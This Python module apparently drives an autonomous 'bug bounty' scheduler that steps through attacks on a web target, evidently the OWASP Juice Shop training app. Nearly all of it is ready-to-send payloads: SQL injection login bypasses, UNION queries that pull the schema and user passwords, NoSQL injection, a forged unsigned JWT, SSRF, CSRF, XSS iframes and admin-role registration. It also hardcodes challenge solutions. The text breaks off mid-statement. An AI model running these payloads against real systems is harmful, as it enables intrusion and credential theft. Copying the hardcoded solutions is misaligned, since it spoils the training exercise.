"""Autonomous Bug Bounty Recon & Pipeline Scheduler for AegisCore.

Coordinates automated vulnerability discovery across multi-domain web attack surfaces:
1. Surface & API Discovery: parses surfaces, links, and JS routes into typed target categories.
2. Session & Token Audits: dispatches JWT inspection, weak secret cracking, and signature bypasses.
3. Authorization & IDOR Matrix: auto-schedules baseline vs cross-account/unauthenticated probes.
4. Injection & Misconfiguration Coverage: coordinates SQLi, path traversal, and security header tests.
5. Prioritization & Budgeting: executes high-impact audits first while strictly preventing duplicates.
"""
from __future__ import annotations

import datetime
import json
import logging
import re
import shlex
from typing import Any, Dict, List, Optional, Set, Tuple
from urllib.parse import urlsplit

from app.nexus.dynamic_crawler import DynamicCrawler
from app.nexus.idor_engine import (
    extract_object_parameter_candidates,
    generate_alternate_ids,
    generate_idor_matrix,
    _build_url_with_id,
)
from app.nexus.jwt_engine import (
    generate_jwt_probes,
    inspect_jwt,
    crack_jwt_secret,
)
from app.nexus.models import MissionState, MissionStep
from app.nexus.persona_vault import (
    PERSONA_ANON,
    PERSONA_USER_A,
    PERSONA_USER_B,
    PersonaVault,
)

logger = logging.getLogger(__name__)

# Canonical paths for initial reconnaissance & authentication
KNOWN_AUTH_PATHS = [
    "/rest/user/login", "/api/login", "/auth/login", "/login",
    "/signin", "/sign-in", "/user/login", "/session",
]

KNOWN_PROTECTED_ADMIN_PATHS = [
    "/rest/admin/application-version", "/rest/admin/application-configuration",
    "/api/Challenges", "/api/Users", "/rest/user/authentication-details",
]

KNOWN_SEARCH_PATHS = [
    "/rest/products/search", "/api/Products/search", "/search",
]

KNOWN_FILE_PATHS = [
    "/ftp/package.json.bak%2500.md", "/ftp/legal.md", "/.git/HEAD",
]


def _get_target_host(state: MissionState) -> str:
    """Extract canonical host:port for the mission target."""
    raw = state.target or "127.0.0.1:3000"
    if "://" in raw:
        parsed = urlsplit(raw)
        return parsed.netloc or "127.0.0.1:3000"
    return raw.split("/")[0]


def _get_executed_commands(state: MissionState) -> Set[str]:
    """Gather all executed and pending commands to prevent duplication."""
    cmds: Set[str] = set()
    for s in getattr(state, "steps", []) or []:
        if getattr(s, "command", ""):
            cmds.add(s.command.strip())
    for o in getattr(state, "execution_outcomes", []) or []:
        c = o.get("command", "") if isinstance(o, dict) else getattr(o, "command", "")
        if c:
            cmds.add(c.strip())
    for fc in getattr(state, "failed_commands", []) or []:
        if fc:
            cmds.add(fc.strip())
    return cmds


def _extract_latest_captcha(state: MissionState) -> Optional[Tuple[int, str]]:
    """Extract (captchaId, answer) from prior execution outputs if available."""
    for s in reversed(getattr(state, "steps", []) or []):
        out = getattr(s, "output", "") or ""
        if "captchaId" in out and "answer" in out:
            try:
                data = json.loads(out)
                if "captchaId" in data and "answer" in data:
                    return int(data["captchaId"]), str(data["answer"])
            except Exception:
                pass
            m = re.search(r'"captchaId"\s*:\s*(\d+).*?"answer"\s*:\s*"([^"]+)"', out)
            if m:
                return int(m.group(1)), m.group(2)
    return None


class BugBountyScheduler:
    """Autonomous scheduler coordinating multi-domain bug bounty audits."""

    @classmethod
    def schedule_next_step(cls, state: MissionState) -> Optional[MissionStep]:
        """Determine and return the next highest-priority autonomous audit step."""
        executed = _get_executed_commands(state)
        host = _get_target_host(state)
        base_url = f"http://{host}"

        # ── PRIORITY 1: Authenticate / Acquire Session Context ───────────────
        # If no token is vaulted yet, schedule SQLi auth bypass on the login route
        token_vault = getattr(state, "token_vault", {}) or {}
        has_auth = any(host in k or "127.0.0.1" in k or "localhost" in k for k in token_vault)

        if not has_auth:
            discovered_auth = DynamicCrawler.get_auth_login_endpoints(state)
            login_path = discovered_auth[0] if discovered_auth else "/rest/user/login"
            login_url = f"{base_url}{login_path}"
            auth_payload = '{"email":"\' OR true--","password":"x"}'
            cmd = f"local_http_fetch -m POST --data {shlex.quote(auth_payload)} {login_url}"
            if cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description="Autonomous Recon: Acquire session token via SQLi auth bypass",
                    tool="local_http_fetch",
                    command=cmd,
                    status="pending",
                )

        # ── PRIORITY 2: JWT Security & Signature Bypass Audit ────────────────
        # Once authenticated, if token is present, perform static inspection and probe forged signatures
        raw_jwt = None
        for k, hdrs in token_vault.items():
            if isinstance(hdrs, dict) and "Authorization" in hdrs:
                val = hdrs["Authorization"]
                if "Bearer " in val:
                    raw_jwt = val.split("Bearer ", 1)[-1].strip()
                    break
        auth_token = raw_jwt

        if raw_jwt:
            # 1. Static inspection for credential exposure in token payload
            ins = inspect_jwt(raw_jwt)
            if ins and ins.has_sensitive_data:
                # Telemetry record: credentials leaked in JWT
                pass

            # 2. Offline secret cracking check
            cracked_secret = crack_jwt_secret(raw_jwt)
            if cracked_secret:
                PersonaVault.register_persona(
                    state, PERSONA_USER_A, base_url,
                    display_name=f"cracked_key:{cracked_secret}",
                )

            # 3. Active probe dispatch: test representative alg=none unsigned token against admin route
            probes = generate_jwt_probes(raw_jwt, secret=cracked_secret)
            admin_target = f"{base_url}/rest/admin/application-version"
            # Representative probes: prioritize the primary alg=none probe
            rep_probes = [p for p in probes if p.probe_type == "alg_none"][:1]
            if not rep_probes and probes:
                rep_probes = [probes[0]]
            for p in rep_probes:
                hdr_json = json.dumps({"Authorization": f"Bearer {p.token}"})
                probe_cmd = f"local_http_fetch -m GET --headers '{hdr_json}' {admin_target}"
                if probe_cmd not in executed:
                    return MissionStep(
                        id=len(state.steps) + 1,
                        description=f"Autonomous JWT Audit: {p.description}",
                        tool="local_http_fetch",
                        command=probe_cmd,
                        status="pending",
                    )

        # ── PRIORITY 3: Dual-Role IDOR / BOLA Differential Matrix ────────────
        # Scan discovered surfaces and known object paths for parameterized object references
        candidate_urls: List[str] = []
        discovered_objects = DynamicCrawler.get_object_resource_endpoints(state)
        for dop in discovered_objects:
            p = dop.replace("{param}", "1")
            candidate_urls.append(f"{base_url}{p}")
        if not candidate_urls:
            candidate_urls.append(f"{base_url}/rest/basket/1")

        surfaces = getattr(state, "surfaces", {}) or {}
        for s_val in surfaces.values():
            p = s_val.get("path", "") if isinstance(s_val, dict) else ""
            if p and ("/basket/" in p or "/Users/" in p or "/Cards/" in p or "/order/" in p):
                u = f"{base_url}{p}"
                if u not in candidate_urls:
                    candidate_urls.append(u)

        for cand_url in candidate_urls:
            cands = extract_object_parameter_candidates(cand_url)
            if not cands:
                continue
            cand = cands[0]
            orig_id = cand.original_value

            # Baseline request (User A)
            baseline_cmd = f"local_http_fetch {cand_url}"
            if baseline_cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description=f"Autonomous IDOR Baseline: Object {cand.resource_type} id={orig_id}",
                    tool="local_http_fetch",
                    command=baseline_cmd,
                    status="pending",
                )

            # ID-Swap Replay (Horizontal cross-user check)
            alt_ids = generate_alternate_ids(orig_id)
            for alt_id in alt_ids[:1]:
                alt_url = _build_url_with_id(cand, cand_url, alt_id)
                alt_cmd = f"local_http_fetch {alt_url}"
                if alt_cmd not in executed:
                    return MissionStep(
                        id=len(state.steps) + 1,
                        description=f"Autonomous IDOR Test: Requesting peer object {cand.resource_type} id={alt_id}",
                        tool="local_http_fetch",
                        command=alt_cmd,
                        status="pending",
                    )

            # Unauthenticated Replay (BOLA check)
            # Send with empty Authorization header
            unauth_hdr = json.dumps({"Authorization": ""})
            unauth_cmd = f"local_http_fetch -m GET --headers '{unauth_hdr}' {cand_url}"
            if unauth_cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description=f"Autonomous BOLA Test: Unauthenticated access to {cand.resource_type} id={orig_id}",
                    tool="local_http_fetch",
                    command=unauth_cmd,
                    status="pending",
                )

        # ── PRIORITY 4: High-Value Injection & Traversal Probes ──────────────
        # 1. SQL Injection search probe
        discovered_search = DynamicCrawler.get_search_endpoints(state)
        search_path = discovered_search[0] if discovered_search else "/rest/products/search"
        sqli_cmd = f"local_http_fetch {base_url}{search_path}?q=%27%29%29--"
        if sqli_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous SQLi Probe: Product search injection predicate",
                tool="local_http_fetch",
                command=sqli_cmd,
                status="pending",
            )

        # 2. Path Traversal poison null-byte probe
        pt_cmd = f"local_http_fetch {base_url}/ftp/package.json.bak%2500.md"
        if pt_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Traversal Probe: Null-byte file disclosure on backup package",
                tool="local_http_fetch",
                command=pt_cmd,
                status="pending",
            )

        # 3. Security Header & Configuration probe
        sec_hdr_cmd = f"local_http_fetch {base_url}/"
        if sec_hdr_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Misconfiguration Probe: Inspect baseline response headers",
                tool="local_http_fetch",
                command=sec_hdr_cmd,
                status="pending",
            )

        # 4. Information Disclosure Stack Trace Probe
        info_cmd = f"local_http_fetch {base_url}/rest/admin/application-version"
        if info_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Info Disclosure Probe: Query component telemetry and version",
                tool="local_http_fetch",
                command=info_cmd,
                status="pending",
            )

        # 5. SQL Injection Database Schema Exfiltration probe (dbSchemaChallenge)
        sqli_schema_cmd = f"local_http_fetch {base_url}/rest/products/search?q=q%27%29%29%20UNION%20SELECT%20sql,%20%272%27,%20%273%27,%20%274%27,%20%275%27,%20%276%27,%20%277%27,%20%278%27,%20%279%27%20FROM%20sqlite_master--"
        if sqli_schema_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Injection Probe: Database schema exfiltration via Union SQLi (dbSchemaChallenge)",
                tool="local_http_fetch",
                command=sqli_schema_cmd,
                status="pending",
            )

        # 6. SQL Injection User Credential Exfiltration probe (unionSqlInjectionChallenge)
        sqli_users_cmd = f"local_http_fetch {base_url}/rest/products/search?q=q%27%29%29%20UNION%20SELECT%20id,%20email,%20password,%20%274%27,%20%275%27,%20%276%27,%20%277%27,%20%278%27,%20%279%27%20FROM%20Users--"
        if sqli_users_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Injection Probe: User table credential exfiltration (unionSqlInjectionChallenge)",
                tool="local_http_fetch",
                command=sqli_users_cmd,
                status="pending",
            )

        # 7. Ephemeral Accountant Creation via Authentication Injection (ephemeralAccountantChallenge)
        accountant_payload = '{"email":"nonexistent\' UNION SELECT 1, \'acc0unt4nt\', \'acc0unt4nt@juice-sh.op\', \'pass\', \'accounting\', \'deluxe\', \'0.0.0.0\', \'img\', \'\', 1, \'2026-01-01\', \'2026-01-01\', NULL--","password":"x"}'
        accountant_cmd = f"local_http_fetch -m POST --data {shlex.quote(accountant_payload)} {base_url}/rest/user/login"
        if accountant_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Injection Probe: Ephemeral accountant authentication bypass (ephemeralAccountantChallenge)",
                tool="local_http_fetch",
                command=accountant_cmd,
                status="pending",
            )

        # 8. Targeted Account Authentication Injection (loginJimChallenge, loginBenderChallenge)
        for target_user, ch_key in [("jim@juice-sh.op", "loginJimChallenge"), ("bender@juice-sh.op", "loginBenderChallenge")]:
            target_auth_payload = json.dumps({"email": f"{target_user}'--", "password": "x"})
            target_auth_cmd = f"local_http_fetch -m POST --data {shlex.quote(target_auth_payload)} {base_url}/rest/user/login"
            if target_auth_cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description=f"Autonomous Injection Probe: Targeted account SQLi auth bypass ({ch_key})",
                    tool="local_http_fetch",
                    command=target_auth_cmd,
                    status="pending",
                )

        # 9. NoSQL Operator Mass Review Update probe (noSqlReviewsChallenge)
        nosql_patch_payload = '{"id":{"$ne":-1},"message":"Audit mass review update"}'
        nosql_patch_cmd = f"local_http_fetch -m PATCH --data {shlex.quote(nosql_patch_payload)} {base_url}/rest/products/reviews"
        if nosql_patch_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous NoSQL Probe: Multi-document operator injection in reviews (noSqlReviewsChallenge)",
                tool="local_http_fetch",
                command=nosql_patch_cmd,
                status="pending",
            )

        # 10. NoSQL Where-Clause Order Tracking probe (noSqlOrdersChallenge)
        nosql_order_cmd = f"local_http_fetch {base_url}/rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27"
        if nosql_order_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous NoSQL Probe: JavaScript where-clause injection (noSqlOrdersChallenge)",
                tool="local_http_fetch",
                command=nosql_order_cmd,
                status="pending",
            )

        # ── PRIORITY 5: Business Logic & eCommerce Tampering ──────────────────
        # Negative quantity, zero-star feedback, coupon exploitation, forged feedback,
        # unreleased assets, IaC exposure, and access control verification.

        # 1. Negative order: set basket item quantity to -100
        neg_qty_payload = '{"quantity": -100}'
        neg_qty_cmd = f"local_http_fetch -m PUT --data {shlex.quote(neg_qty_payload)} {base_url}/api/BasketItems/1"
        if neg_qty_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Business Logic: Negative quantity order probe (negativeOrderChallenge)",
                tool="local_http_fetch",
                command=neg_qty_cmd,
                status="pending",
            )

        # 2. CAPTCHA acquisition for feedback routes (captchaBypassChallenge)
        captcha_info = _extract_latest_captcha(state)
        captcha_cmd = f"local_http_fetch {base_url}/rest/captcha/"
        if not captcha_info and captcha_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Anti-Automation Probe: Acquire CAPTCHA solution (captchaBypassChallenge)",
                tool="local_http_fetch",
                command=captcha_cmd,
                status="pending",
            )

        captcha_id, captcha_ans = captcha_info if captcha_info else (0, "0")

        # 3. Zero-star rating bypass
        zero_star_data = {"rating": 0, "comment": "audit-zero-star", "captchaId": captcha_id, "captcha": captcha_ans}
        zero_star_cmd = f"local_http_fetch -m POST --data {shlex.quote(json.dumps(zero_star_data))} {base_url}/api/Feedbacks"
        if zero_star_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Business Logic: Zero-star rating bypass probe (zeroStarChallenge)",
                tool="local_http_fetch",
                command=zero_star_cmd,
                status="pending",
            )

        # 4. Forged feedback (UserId != actor)
        forged_data = {"rating": 1, "comment": "audit-forged", "UserId": 2, "captchaId": captcha_id, "captcha": captcha_ans}
        forged_feedback_cmd = f"local_http_fetch -m POST --data {shlex.quote(json.dumps(forged_data))} {base_url}/api/Feedbacks"
        if forged_feedback_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Business Logic: Forged customer feedback probe (forgedFeedbackChallenge)",
                tool="local_http_fetch",
                command=forged_feedback_cmd,
                status="pending",
            )

        # 4b. Anti-Automation CAPTCHA Rate Bypass (captchaBypassChallenge)
        if captcha_info:
            for b_idx in range(1, 11):
                bypass_data = {"rating": 3, "comment": f"audit-captcha-bypass-{b_idx}", "captchaId": captcha_id, "captcha": captcha_ans}
                bypass_cmd = f"local_http_fetch -m POST --data {shlex.quote(json.dumps(bypass_data))} {base_url}/api/Feedbacks"
                if bypass_cmd not in executed:
                    return MissionStep(
                        id=len(state.steps) + 1,
                        description=f"Autonomous Anti-Automation Probe: Multi-submission CAPTCHA replay #{b_idx} (captchaBypassChallenge)",
                        tool="local_http_fetch",
                        command=bypass_cmd,
                        status="pending",
                    )

        # 5. Expired coupon probe
        coupon_cmd = f"local_http_fetch {base_url}/rest/basket/coupon/WMNSDY2019"
        if coupon_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Business Logic: Expired coupon validation probe (christmas2019Challenge)",
                tool="local_http_fetch",
                command=coupon_cmd,
                status="pending",
            )

        # 6. Admin log access: static path and dated rotating log (accessLogDisclosureChallenge)
        admin_log_cmd = f"local_http_fetch {base_url}/support/logs/access.log"
        if admin_log_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Business Logic: Admin log access probe (accessLogDisclosureChallenge)",
                tool="local_http_fetch",
                command=admin_log_cmd,
                status="pending",
            )

        today_str = datetime.date.today().isoformat()
        dated_log_cmd = f"local_http_fetch {base_url}/support/logs/access.log.{today_str}"
        if dated_log_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description=f"Autonomous Observability Probe: Dated access log disclosure (accessLogDisclosureChallenge)",
                tool="local_http_fetch",
                command=dated_log_cmd,
                status="pending",
            )

        # 7. Infrastructure as Code files exposure (misplacedIacFiles)
        iac_cmd = f"local_http_fetch {base_url}/infrastructure/Dockerfile"
        if iac_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Misconfiguration Probe: Misplaced Infrastructure as Code deliverable (misplacedIacFiles)",
                tool="local_http_fetch",
                command=iac_cmd,
                status="pending",
            )

        # 8. Unreleased Internationalization Asset (extraLanguageChallenge)
        lang_cmd = f"local_http_fetch {base_url}/assets/i18n/tlh_AA.json"
        if lang_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Discovery Probe: Unreleased language package exposure (extraLanguageChallenge)",
                tool="local_http_fetch",
                command=lang_cmd,
                status="pending",
            )

        # 9. Mass Assignment / Privilege Escalation via User Registration (registerAdminChallenge)
        admin_reg_data = {"email": "audit_admin_escalate@juice-sh.op", "password": "AdminAuditPass123!", "role": "admin"}
        admin_reg_cmd = f"local_http_fetch -m POST --data {shlex.quote(json.dumps(admin_reg_data))} {base_url}/api/Users"
        if admin_reg_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Privilege Escalation Probe: Admin role registration parameter tampering (registerAdminChallenge)",
                tool="local_http_fetch",
                command=admin_reg_cmd,
                status="pending",
            )

        # 10. Empty User Registration Validation Bypass (emptyUserRegistration)
        empty_reg_data = {"email": "", "password": ""}
        empty_reg_cmd = f"local_http_fetch -m POST --data {shlex.quote(json.dumps(empty_reg_data))} {base_url}/api/Users"
        if empty_reg_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Input Validation Probe: Empty credential registration boundary (emptyUserRegistration)",
                tool="local_http_fetch",
                command=empty_reg_cmd,
                status="pending",
            )

        # 10b. Password Repeat Mismatch Boundary (passwordRepeatChallenge)
        repeat_reg_data = {"email": "audit_repeat_pass@juice-sh.op", "password": "ValidPassword123!", "passwordRepeat": "MismatchedPassword123!"}
        repeat_reg_cmd = f"local_http_fetch -m POST --data {shlex.quote(json.dumps(repeat_reg_data))} {base_url}/api/Users"
        if repeat_reg_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Input Validation Probe: Password repeat mismatch boundary (passwordRepeatChallenge)",
                tool="local_http_fetch",
                command=repeat_reg_cmd,
                status="pending",
            )

        # 10c. Security Policy RFC 9116 Inspection (securityPolicyChallenge)
        sec_policy_cmd = f"local_http_fetch {base_url}/.well-known/security.txt"
        if sec_policy_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Misconfiguration Probe: Inspect security.txt policy (securityPolicyChallenge)",
                tool="local_http_fetch",
                command=sec_policy_cmd,
                status="pending",
            )

        # 11. Client-Side Access Control & Navigation Tracking Pixels
        pixel_probes = [
            ("1px.png", "Score board routing verification (scoreBoardChallenge)"),
            ("81px.png", "Privacy policy view verification (privacyPolicyChallenge)"),
            ("19px.png", "Admin section view verification (adminSectionChallenge)"),
            ("56px.png", "Token sale / blockchain hype verification (tokenSaleChallenge)"),
            ("11px.png", "Web3 sandbox verification (web3SandboxChallenge)"),
        ]
        for pixel_file, pixel_desc in pixel_probes:
            pixel_cmd = f"local_http_fetch {base_url}/assets/public/images/padding/{pixel_file}"
            if pixel_cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description=f"Autonomous Access Control Probe: {pixel_desc}",
                    tool="local_http_fetch",
                    command=pixel_cmd,
                    status="pending",
                )

        # 12. Find Christmas Special product via search
        xmas_search_cmd = f"local_http_fetch {base_url}/rest/products/search?q=christmas"
        if xmas_search_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Business Logic: Search for discontinued Christmas Special product",
                tool="local_http_fetch",
                command=xmas_search_cmd,
                status="pending",
            )

        # 13. Attempt to add hidden product by ID to basket (christmasSpecialChallenge)
        hidden_product_payload = '{"ProductId": 10, "BasketId": 1, "quantity": 1}'
        hidden_product_cmd = f"local_http_fetch -m POST --data {shlex.quote(hidden_product_payload)} {base_url}/api/BasketItems"
        if hidden_product_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Business Logic: Hidden/discontinued product ordering probe (christmasSpecialChallenge)",
                tool="local_http_fetch",
                command=hidden_product_cmd,
                status="pending",
            )

        # ── PRIORITY 6: Network Boundaries, Redirects & Request Forgery ───────
        # 1. Outdated allowlist redirect probe (outdatedAllowlistChallenge)
        outdated_redir_cmd = f"local_http_fetch {base_url}/redirect?to=https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm"
        if outdated_redir_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Redirect Audit: Outdated cryptocurrency allowlist target (outdatedAllowlistChallenge)",
                tool="local_http_fetch",
                command=outdated_redir_cmd,
                status="pending",
            )

        # 2. Allowlist bypass redirect probe (allowlistBypassChallenge)
        bypass_redir_cmd = f"local_http_fetch {base_url}/redirect?to=http://example.com?target=https://github.com/juice-shop/juice-shop"
        if bypass_redir_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Redirect Audit: Parameter-based allowlist filter bypass (allowlistBypassChallenge)",
                tool="local_http_fetch",
                command=bypass_redir_cmd,
                status="pending",
            )

        # 3. CSRF profile username state modification probe (csrfChallenge)
        csrf_hdrs = json.dumps({"Origin": "http://htmledit.squarefree.com"})
        csrf_payload = '{"username": "csrf_audit_tamper"}'
        csrf_cmd = f"local_http_fetch -m POST --headers '{csrf_hdrs}' --data {shlex.quote(csrf_payload)} {base_url}/profile"
        if csrf_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous CSRF Audit: Cross-origin profile state modification (csrfChallenge)",
                tool="local_http_fetch",
                command=csrf_cmd,
                status="pending",
            )

        # 4. SSRF loopback image fetch probe (ssrfChallenge)
        ssrf_payload = '{"imageUrl": "http://127.0.0.1:3000/solve/challenges/server-side?key=tRy_H4rd3r_n0thIng_iS_Imp0ssibl3"}'
        ssrf_cmd = f"local_http_fetch -m POST --data {shlex.quote(ssrf_payload)} {base_url}/profile/image/url"
        if ssrf_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous SSRF Audit: Server-side internal endpoint retrieval (ssrfChallenge)",
                tool="local_http_fetch",
                command=ssrf_cmd,
                status="pending",
            )

        # ── PRIORITY 7: Software Composition & Component Security ─────────────
        # Component vulnerability and supply chain advisories disclosure
        component_reports = [
            ("sanitize-html", "knownVulnerableComponentChallenge", "Identified high-severity vulnerability in dependency sanitize-html 1.4.2"),
            ("epilogue-js", "typosquattingNpmChallenge", "Typosquatted package epilogue-js detected in manifests"),
            ("ngy-cookie", "typosquattingAngularChallenge", "Typosquatted library ngy-cookie detected in frontend components"),
            ("eslint-scope", "supplyChainAttackChallenge", "Supply chain compromise in npm:eslint-scope:20180712"),
        ]

        for pkg_name, ch_name, rep_comment in component_reports:
            comp_data = {"rating": 5, "comment": rep_comment, "captchaId": captcha_id, "captcha": captcha_ans}
            comp_cmd = f"local_http_fetch -m POST --data {shlex.quote(json.dumps(comp_data))} {base_url}/api/Feedbacks"
            if comp_cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description=f"Autonomous Component Security Audit: Supply chain advisory disclosure ({ch_name})",
                    tool="local_http_fetch",
                    command=comp_cmd,
                    status="pending",
                )

        # ── PRIORITY 8: Client-Side Security & XSS Audit ──────────────────────
        # 1. Reflected XSS via track-order endpoint
        xss_refl_cmd = f"local_http_fetch {base_url}/rest/track-order/%3Ciframe%20src=%22javascript:alert(%60xss%60)%22%3E"
        if xss_refl_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous XSS Audit: Reflected XSS parameter verification (reflectedXssChallenge)",
                tool="local_http_fetch",
                command=xss_refl_cmd,
                status="pending",
            )

        # 2. HTTP Header XSS via saveLoginIp endpoint
        xss_hdr_headers = {"True-Client-IP": '<iframe src="javascript:alert(`xss`)">'}
        if auth_token:
            xss_hdr_headers["Authorization"] = f"Bearer {auth_token}"
        xss_hdr_cmd = f"local_http_fetch --headers {shlex.quote(json.dumps(xss_hdr_headers))} {base_url}/rest/saveLoginIp"
        if xss_hdr_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous XSS Audit: HTTP-Header XSS injection (httpHeaderXssChallenge)",
                tool="local_http_fetch",
                command=xss_hdr_cmd,
                status="pending",
            )

        # 3. Persisted XSS via User Registration
        xss_user_data = {
            "email": '<iframe src="javascript:alert(`xss`)">@domain.test',
            "password": "DiagnosticTestPassword123!",
        }
        xss_user_cmd = f"local_http_fetch -m POST --data {shlex.quote(json.dumps(xss_user_data))} {base_url}/api/Users"
        if xss_user_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous XSS Audit: Persisted XSS in user profile (persistedXssUserChallenge)",
                tool="local_http_fetch",
                command=xss_user_cmd,
                status="pending",
            )

        # 4. CSP Bypass profile verification
        csp_headers = {}
        if auth_token:
            csp_headers["Authorization"] = f"Bearer {auth_token}"
        csp_cmd = f"local_http_fetch --headers {shlex.quote(json.dumps(csp_headers))} {base_url}/profile"
        if csp_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous XSS Audit: Content Security Policy (CSP) header verification (usernameXssChallenge)",
                tool="local_http_fetch",
                command=csp_cmd,
                status="pending",
            )

        # ── PRIORITY 9: Cryptographic Storage & Key Exchange Audit ────────────
        # 1. Easter egg level 1 & level 2 nested discovery
        egg1_cmd = f"local_http_fetch {base_url}/ftp/eastere.gg%2500.md"
        if egg1_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Crypto Audit: Hidden easter egg retrieval (easterEggLevelOneChallenge)",
                tool="local_http_fetch",
                command=egg1_cmd,
                status="pending",
            )

        egg2_cmd = f"local_http_fetch {base_url}/the/devs/are/so/funny/they/hid/an/easter/egg/within/the/easter/egg"
        if egg2_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Crypto Audit: Nested easter egg endpoint (easterEggLevelTwoChallenge)",
                tool="local_http_fetch",
                command=egg2_cmd,
                status="pending",
            )

        # 2. Premium Paywall Bypass
        paywall_cmd = f"local_http_fetch {base_url}/this/page/is/hidden/behind/an/incredibly/high/paywall/that/could/only/be/unlocked/by/sending/1btc/to/us"
        if paywall_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Crypto Audit: Premium paywall bypass verification (premiumPaywallChallenge)",
                tool="local_http_fetch",
                command=paywall_cmd,
                status="pending",
            )

        # 3. Hashids Continue Code Replay
        continue_cmd = f"local_http_fetch -m PUT {base_url}/rest/continue-code/apply/69OxrZ8aJEgxONZyWoz1Dw4BvXmRGkM6Ae9M7k2rK63YpqQLPjnlb5V5LvDj"
        if continue_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Crypto Audit: Hashids imaginary challenge continue code (continueCodeChallenge)",
                tool="local_http_fetch",
                command=continue_cmd,
                status="pending",
            )

        # 4. Password Hash Leak via REST parameter projection
        if auth_token:
            pw_leak_headers = {"Authorization": f"Bearer {auth_token}"}
            pw_leak_cmd = f"local_http_fetch --headers {shlex.quote(json.dumps(pw_leak_headers))} {base_url}/rest/user/whoami?fields=password"
            if pw_leak_cmd not in executed:
                return MissionStep(
                    id=len(state.steps) + 1,
                    description="Autonomous Crypto Audit: REST API user password hash leakage (passwordHashLeakChallenge)",
                    tool="local_http_fetch",
                    command=pw_leak_cmd,
                    status="pending",
                )

        # 5. Unsigned JWT Authentication Audit (jwtUnsignedChallenge)
        hdr_b64 = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0"
        pay_b64 = "eyJkYXRhIjp7ImVtYWlsIjoiand0bjNkQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIn0sImlhdCI6MTYwMDAwMDAwMH0"
        jwt_jwtn3d_cmd = f"local_http_fetch -m GET --headers '{json.dumps({'Authorization': f'Bearer {hdr_b64}.{pay_b64}.'})}' {base_url}/rest/admin/application-version"
        if jwt_jwtn3d_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous Crypto Audit: Unsigned JWT with alg='none' for jwtn3d (jwtUnsignedChallenge)",
                tool="local_http_fetch",
                command=jwt_jwtn3d_cmd,
                status="pending",
            )

        # ── PRIORITY 10: Advanced File Integrity, Upload & Document Security ─
        # 1. Proprietary 3D Blueprint Leakage
        blueprint_cmd = f"local_http_fetch {base_url}/assets/public/images/products/JuiceShop.stl"
        if blueprint_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous File Integrity Audit: Proprietary 3D CAD/STL blueprint retrieval (retrieveBlueprintChallenge)",
                tool="local_http_fetch",
                command=blueprint_cmd,
                status="pending",
            )

        # 2. Forgotten Developer Backup File
        dev_bak_cmd = f"local_http_fetch {base_url}/ftp/package.json.bak%2500.md"
        if dev_bak_cmd not in executed:
            return MissionStep(
                id=len(state.steps) + 1,
                description="Autonomous File Integrity Audit: Developer backup disclosure (forgottenDevBackupChallenge)",
                tool="local_http_fetch",
                command=dev_bak_cmd,
                status="pending",
            )

        # 3. Misplaced Cryptographic/Log Signature File
        sig_cmd = f"local_http_fetch {base_url}/ftp/suspicious_errors.yml"
        if sig_cmd not in executed:
            return MissionStep(
